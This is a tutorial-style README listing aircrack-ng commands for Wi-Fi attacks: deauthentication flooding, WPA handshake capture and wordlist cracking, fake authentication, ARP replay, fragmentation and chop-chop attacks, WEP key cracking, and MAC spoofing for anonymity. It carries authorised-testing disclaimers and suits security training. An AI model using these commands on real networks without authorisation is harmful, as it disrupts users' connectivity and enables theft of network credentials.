# Wireless Network Analysis and Testing Guide

This repository provides a comprehensive set of commands for analyzing and testing wireless networks using the aircrack-ng suite and related tools.
These commands are intended for educational purposes and authorized security testing only. Ensure you have explicit permission to perform these actions on the target network.

## Prerequisites

* A Linux system with wireless network tools installed (aircrack-ng suite).
* A compatible wireless network adapter that supports monitor mode and packet injection.
* Root privileges for most commands.
* A wordlist file for password cracking (e.g., wordlist.txt).
* Basic understanding of wireless networking concepts (e.g., BSSIDs, channels, handshakes).

## Setup Instructions

Install Required Tools
Install the aircrack-ng suite:
```
sudo apt-get update
sudo apt-get install aircrack-ng
```

## Verify Wireless Adapter 
Check if your wireless adapter is recognized:
```
lsusb
```

## Enable Monitor Mode
Stop processes that may interfere with monitor mode and enable it:
```
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```

This sets wlan0 to monitor mode (may create wlan0mon).


## Commands 

## 1. List USB Devices
Check for connected USB devices, including your wireless adapter:
```
lsusb
```

## 2. Scan Wireless Networks
Capture available wireless networks on wlan0:
```
airodump-ng wlan0
```
This lists nearby access points, their BSSIDs, channels, encryption types, and connected clients.

## 3. Set Wireless Channel
Set the wireless interface to a specific channel (e.g., channel 7):
```
sudo iwconfig wlan0 channel 7
```
## 4. Capture Packets from a Specific Access Point
Capture packets for a specific access point using its BSSID and channel:
```
sudo airodump-ng wlan0 --bssid C6:FA:66:DC:58:22 --channel 6 -w capture
```

* --bssid: Target access point's MAC address.
* --channel: Channel of the target network.
* -w capture: Saves output to files prefixed with capture (e.g., capture-01.cap).

## 5. Perform Deauthentication Attack
Send deauthentication packets to force clients to reconnect, potentially capturing a handshake (use with caution and only on authorized networks):
```
sudo aireplay-ng --deauth 0 -a C6:FA:66:DC:58:22 wlan0
```
Or target a specific client:
```
sudo aireplay-ng --deauth 0 -a <Access point BSSID> -c <Station BSSID> wlan0
```

* --deauth 0: Sends continuous deauthentication packets.
* -a: Access point BSSID.
* -c: Client (station) BSSID.

## 6. Crack Captured Handshake
Attempt to crack a captured handshake using a wordlist:
```
sudo aircrack-ng -w wordlist.txt capture-01.cap
```

* -w: Path to the wordlist file.
* capture-01.cap: Captured packet file containing the handshake.

## 7. Additional Commands

Check Monitor Mode Status
Verify if the interface is in monitor mode:
```
iwconfig wlan0
```

* Stop Monitor Mode
Revert the interface to managed mode and restart network services:
```
sudo airmon-ng stop wlan0mon
sudo service NetworkManager restart
```

* Filter by ESSID 
Capture packets for a specific network name (ESSID):
```
sudo airodump-ng wlan0 --essid <Network Name> -w capture
```

* Test Packet Injection
 Verify if your adapter supports packet injection:
```
sudo aireplay-ng -9 wlan0
```

* Monitor Signal Strength
 Continuously monitor signal strength of a specific access point:
```
sudo airodump-ng wlan0 --bssid C6:FA:66:DC:58:22 --channel 6 --showack
```

* --showack: Displays acknowledgment frames for signal quality analysis.


* Fake Authentication Attack
 Associate with an access point to perform advanced attacks:

```
sudo aireplay-ng --fakeauth 0 -a C6:FA:66:DC:58:22 -h <Your MAC Address> wlan0
```

* -h: Your wireless adapter’s MAC address.


* ARP Replay Attack
  Amplify traffic to capture more packets or handshakes:
```
sudo aireplay-ng --arpreplay -b C6:FA:66:DC:58:22 -h <Your MAC Address> wlan0
```

* -b: Access point BSSID.
* Requires a captured ARP packet for replay.


* Check Captured Handshake
  Verify if a handshake is present in the capture file:
```
aircrack-ng capture-01.cap
```

* Clean Capture Files
  Remove unnecessary packets to reduce file size:
```
sudo airutil-ng clean capture-01.cap -o cleaned-capture.cap
```

* List Available Interfaces
  Display all network interfaces:
```
iwconfig
```

* Change MAC Address
  Spoof your MAC address for anonymity (stop monitor mode first):
```
sudo ifconfig wlan0 down
sudo macchanger -r wlan0
sudo ifconfig wlan0 up
```

* Capture IVs for WEP Networks
Collect Initialization Vectors (IVs) for WEP cracking:
```
sudo airodump-ng wlan0 --bssid C6:FA:66:DC:58:22 --channel 6 --ivs -w wep-capture
```

* --ivs: Saves only IVs for WEP cracking.


* Crack WEP Key
  Attempt to crack a WEP key using collected IVs:
```
sudo aircrack-ng -b C6:FA:66:DC:58:22 wep-capture-01.ivs
```

* Fragmentation Attack
  Perform a fragmentation attack to generate more packets:
```
sudo aireplay-ng --fragment -b C6:FA:66:DC:58:22 -h <Your MAC Address> wlan0
```

* Chop-Chop Attack
  Decrypt packets without knowing the WEP key:
```
sudo aireplay-ng --chopchop -b C6:FA:66:DC:58:22 -h <Your MAC Address> wlan0
```


Notes

* Always ensure you have explicit permission to test the target network.
* Replace wlan0, BSSID, ESSID, and file paths with your specific values.
* Use a strong, comprehensive wordlist (e.g., rockyou.txt) for better chances of cracking passwords.
* Monitor mode may disrupt normal Wi-Fi connectivity on the adapter.
* Ensure your wireless adapter supports monitor mode and packet injection (e.g., Atheros AR9271, Ralink RT3070, or Realtek RTL8187 chipsets).
* Capturing handshakes may require multiple deauthentication attempts or targeting active clients.
* WEP-specific attacks (e.g., IVs collection, fragmentation) apply only to WEP-encrypted networks, which are less common today.

## Troubleshooting

* No Networks Found: Ensure the adapter is in monitor mode and try switching channels.
* Injection Not Working: Verify adapter compatibility with aireplay-ng -9 wlan0.
* Handshake Not Captured: Increase deauthentication attempts, target specific clients, or use ARP replay to generate traffic.
* Adapter Not Detected: Check USB connection or driver installation.
* Slow Cracking Process: Use a more powerful system or GPU-accelerated tools like hashcat.

## Disclaimer
This guide is for educational and authorized testing purposes only. Unauthorized use of these tools on networks you do not own or have permission to test is illegal and unethical.
Always comply with local laws and regulations.
